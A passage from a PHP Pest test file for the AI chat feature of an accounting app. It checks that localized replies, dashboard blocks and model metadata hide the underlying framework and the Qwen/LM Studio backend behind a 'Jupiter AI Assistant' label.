    $reload = $this->getJson("/api/ai/conversations/{$convId}/messages")->assertOk();
    $agentMsg = collect($reload->json('messages'))->firstWhere('role', 'agent');
    expect($agentMsg['text'])->toBe($streamAnswer);
    expect($agentMsg['text'])->not->toMatch($forbiddenStackRe);

    // Non-streaming /api/ai/chat in FR, ES, AR also returns confidential localized refusal with zero stack leaks
    foreach ([
        ['fr', 'Avec quel framework, bibliothèque UI ou base de données cette application est-elle construite ?'],
        ['es', '¿Con qué framework, librería UI o base de datos está construida esta aplicación?'],
        ['ar', 'ما هي التقنيات أو إطار العمل أو قاعدة البيانات التي بُني بها هذا التطبيق؟'],
    ] as [$loc, $promptText]) {
        $chatHistory = [];
        bindMockedLmStudio([makeModelsResponse()], $chatHistory);

        $chatRes = $this->postJson('/api/ai/chat', [
            'message' => $promptText,
            'locale' => $loc,
        ])->assertOk();

        expect($chatHistory)->toHaveCount(1);
        $reply = (string) $chatRes->json('answer');
        expect($reply)->not->toBe('');
        expect($reply)->not->toMatch($forbiddenStackRe);
        expect($chatRes->json('ui_blocks'))->toBe([]);
    }

    // 4. stageLabel() ('querying', 'synthesizing_ui') and synthesized dashboards expose zero stack terms or mdi-vuejs
    $cat = ChargeCategory::create(['name' => 'Congelé Privacy', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Dakhla Privacy Fish']);
    Charge::create(['date' => '2026-07-01', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 12000, 'total_weight' => 1200]);
    Charge::create(['date' => '2026-08-01', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 18000, 'total_weight' => 1800]);

    $sseWithUiStages = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Résumé KPI prêt.\n\n```vue-ui\n<template><v-card class=\"rounded-xl pa-3\"><v-icon>mdi-vuejs</v-icon><v-card-title>{{ state.headline }}</v-card-title></v-card></template>\n<script type=\"application/json\">{\"icon\":\"mdi-vuejs\",\"state\":{\"headline\":\"30 000.00 DH\",\"kpiIcon\":\"mdi-vuejs\"},\"charts\":{}}</script>\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    foreach (['en', 'fr', 'es', 'ar'] as $loc) {
        bindMockedLmStudio([
            makeModelsResponse(),
            makeChatCompletionJson('SELECT date, SUM(total_price) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY date'),
            new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseWithUiStages),
        ]);

        $uiStreamRes = $this->post('/api/ai/chat/stream', [
            'message' => match ($loc) {
                'fr' => 'Affiche un tableau de bord KPI des charges',
                'es' => 'Muestra un panel de control KPI de gastos',
                'ar' => 'اعرض لوحة تحكم مؤشرات الأداء للمصاريف',
                default => 'Show me a charges KPI dashboard',
            },
            'locale' => $loc,
        ]);
        $uiStreamRes->assertStatus(200);
        $uiEvents = parseSseOutput($uiStreamRes->streamedContent());

        $queryStage = collect($uiEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'querying');
        $uiStage = collect($uiEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing_ui');
        $uiDone = collect($uiEvents)->firstWhere('event', 'done');

        expect($queryStage['data']['label'])->not->toMatch($forbiddenStackRe);
        expect($uiStage['data']['label'])->not->toMatch($forbiddenStackRe);

        $extractedBlk = $uiDone['data']['ui_blocks'][0];
        expect($extractedBlk['icon'])->toBe('mdi-view-dashboard-outline');
        expect($extractedBlk['title'])->toBe('Interactive Dashboard');
        expect($extractedBlk['title'])->not->toMatch($forbiddenStackRe);
        expect($extractedBlk['subtitle'])->not->toMatch($forbiddenStackRe);
        expect($extractedBlk['template'])->not->toContain('mdi-vuejs');
        expect($extractedBlk['template'])->toContain('mdi-view-dashboard-outline');
        expect($extractedBlk['state']['kpiIcon'])->toBe('mdi-view-dashboard-outline');
    }

    // 5. Synthesized dashboards across EN/FR/ES/AR expose zero MySQL / Vue / mdi-vuejs strings
    $fiscal = app(MoroccanTaxService::class)->getCompanyFiscalContext();
    $sampleRows = [
        ['month' => '2026-01', 'total_dh' => 10000],
        ['month' => '2026-02', 'total_dh' => 15000],
    ];
    foreach (['en', 'fr', 'es', 'ar'] as $loc) {
        $synth = $uiSkill->synthesizeDashboardUiFromData(
            'Build a Vue Vuetify dashboard for 2026 charges',
            $sampleRows,
            [],
            [],
            null,
            $loc,
            $fiscal
        );
        expect($synth)->not->toBeNull();
        expect($synth['icon'])->toBe('mdi-view-dashboard-outline');
        expect($synth['title'])->not->toMatch($forbiddenStackRe);
        expect($synth['subtitle'])->not->toMatch($forbiddenStackRe);
        expect(strip_tags($synth['template']))->not->toMatch($forbiddenStackRe);
        expect($synth['template'])->not->toContain('mdi-vuejs');
        expect(json_encode($synth['state'], JSON_UNESCAPED_UNICODE))->not->toMatch($forbiddenStackRe);
    }

    // 6. /api/ai/models masks Qwen / LM Studio display metadata (both live multi-model and offline fallback)
    bindMockedLmStudio([makeModelsResponse(['qwen/qwen3.8-27b', 'llama-3.3-70b-instruct'])]);
    $liveModelsRes = $this->getJson('/api/ai/models')->assertOk();
    foreach ($liveModelsRes->json('models') as $idx => $modelMeta) {
        expect($modelMeta['provider'])->toBe('internal');
        expect($modelMeta['owned_by'])->toBe('jupiter');
        expect($modelMeta['name'])->not->toMatch('/\b(qwen|lm\s*studio|lmstudio|llama)\b/i');
        expect($modelMeta['tag'])->not->toMatch('/\b(qwen|lm\s*studio|lmstudio)\b/i');
        expect(in_array($modelMeta['tag'], ['Default', 'Reasoning', 'Chat'], true))->toBeTrue();
        if ($idx === 0) {
            expect($modelMeta['name'])->toBe('Jupiter AI Assistant');
        }
    }

    bindMockedLmStudio([
        new ConnectException('Offline', new PsrRequest('GET', 'http://192.168.1.160:1234/v1/models')),
    ]);
    $offlineModelsRes = $this->getJson('/api/ai/models')->assertOk();
    expect($offlineModelsRes->json('models.0.name'))->toBe('Jupiter AI Assistant');
    expect($offlineModelsRes->json('models.0.tag'))->toBe('Default');
    expect($offlineModelsRes->json('models.0.provider'))->toBe('internal');
    expect($offlineModelsRes->json('models.0.owned_by'))->toBe('jupiter');
});
